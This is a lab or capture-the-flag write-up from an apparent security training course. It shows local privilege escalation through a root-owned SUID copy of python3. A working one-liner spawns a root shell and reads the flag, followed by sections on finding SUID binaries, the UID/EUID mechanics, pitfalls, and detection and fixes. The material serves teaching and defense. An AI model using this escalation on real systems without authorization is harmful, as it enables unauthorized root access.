# C01 · Station B — SUID Interpreter (`suid-python`) · ★☆☆☆

> **Chapter:** [[Chapter-01-Overview]] · **Next:** [[C01-Station-C-PATH-Hijack]]
> **Host:** `hollow-fileproc-01` (`target-suid`) · **Target:** `/usr/local/bin/suid-python` (SUID root)
> **The bug:** a root-owned SUID copy of `python3`. A SUID interpreter runs whatever code you hand it as root → root shell.

Station A needed a [GTFOBins](https://gtfobins.github.io/) recipe; a SUID interpreter needs none — the exploit is just "write code."

---

## 1. Exploit — do this first

```bash
labuser1@target-suid:~$ /usr/local/bin/suid-python -c 'import os; os.setuid(0); os.system("/bin/bash")'
root@target-suid:/home/labuser1# id
uid=0(root) gid=1001(labuser1) groups=1001(labuser1)
root@target-suid:/home/labuser1# cat /root/flag.txt
R2R{su1d_b1ts_are_forever_check_your_perms}
```

| Token | What it does |
|---|---|
| `/usr/local/bin/suid-python` | the SUID copy — **not** `/usr/bin/python3`, which has no root |
| `-c '…'` | run this one-liner; no script file touches disk |
| `os.setuid(0)` | set real + effective + saved UID all to `0` — allowed because the SUID bit already made EUID `0` |
| `os.system("/bin/bash")` | spawn a shell; UID==EUID==0, so bash keeps root (no `-p` needed) |

---

## 2. How you find it

```bash
labuser1@target-suid:~$ find / -perm -4000 -type f 2>/dev/null
/usr/local/bin/suid-find
/usr/local/bin/suid-python      # ← a SUID interpreter is never legitimate
/usr/local/bin/logstats
/usr/local/bin/logreader
/usr/local/bin/report
...
labuser1@target-suid:~$ ls -l /usr/local/bin/suid-python
-rwsr-xr-x 1 root root ... /usr/local/bin/suid-python
labuser1@target-suid:~$ /usr/local/bin/suid-python --version
Python 3.12.3
```

`find / -perm -4000 -type f` lists every SUID file; the `s` in `-rwsr-xr-x` is the SUID bit. The Dockerfile builds this one with a plain `cp /usr/bin/python3 /usr/local/bin/suid-python && chmod 4755` — a renamed interpreter wearing root.

---

## 3. Why it works

SUID sets the process EUID to the file's owner (root). Launching the interpreter hands you a REPL whose EUID is already `0`, and an interpreter runs whatever its caller supplies — so your code runs as root. `os.setuid(0)` then pins the real UID to `0` so the spawned bash has no lower UID to drop back to.

Prove EUID is root from the very first line:

```bash
labuser1@target-suid:~$ /usr/local/bin/suid-python -c 'import os; print(os.getuid(), os.geteuid())'
1001 0
```

Real UID is still you (`1001`); effective UID is already root (`0`) — just from launching the file. That `0` is the whole game.

---

## 4. Pitfalls

- **Running plain `bash` without `os.setuid(0)`** → UID `1001` ≠ EUID `0`, so bash resets EUID down and you land back as labuser1. Call `os.setuid(0)` first (or use `os.system("/bin/bash -p")`).
- **Typing `python3` instead of the full path** → `/usr/bin/python3` is not SUID; nothing escalates. Always `/usr/local/bin/suid-python`.
- **`LD_PRELOAD` / `PYTHONPATH`** → stripped under secure-execution mode (`AT_SECURE`) for SUID. The surviving library attack is [[C01-Station-E-Shared-Object-Hijack]].
- **Groups don't flip** — `gid=1001` stays, because `os.setuid(0)` only touches UIDs. Add `os.setgid(0)` for a fully-root shell; you can still read the `600` flag as root either way.

---

## 5. Detect & fix

- **Detect:** a SUID `python`/`perl`/`ruby`/`node`/`bash` is almost never legitimate — `find / -perm -4000 -type f 2>/dev/null | xargs -r file | grep -Ei 'python|perl|ruby|lua|node|bash'`. The full interpreter sweep and the `setuid(0)` auditd rule live in [[Blue-Team-Playbook]].
- **Fix:** strip it (`chmod 0755 /usr/local/bin/suid-python`) or delete the duplicate. Never SUID a general interpreter; grant a narrow `sudo` rule or a Linux capability instead, and mount `/home`, `/tmp` with `nosuid`.

---

## 6. What you learned

- A SUID interpreter is an unbounded root primitive — `setuid(0)` + spawn a shell is the same shape for `suid-perl`, `suid-ruby`, `suid-node`, `suid-bash`.
- EUID is the capability bit; `setuid(0)` locks it in so the child shell can't drop — the same UID/EUID model as [[C01-Station-A-GTFOBins-find]] (`-exec /bin/sh -p`).
- You control root's code by writing it outright here; in [[C01-Station-C-PATH-Hijack]] you control which `du` it finds, in [[C01-Station-D-Command-Injection]] the string it runs.

> Next: [[C01-Station-C-PATH-Hijack]] · Related: [[SUID-Privesc-Reference]] · [[Blue-Team-Playbook]]
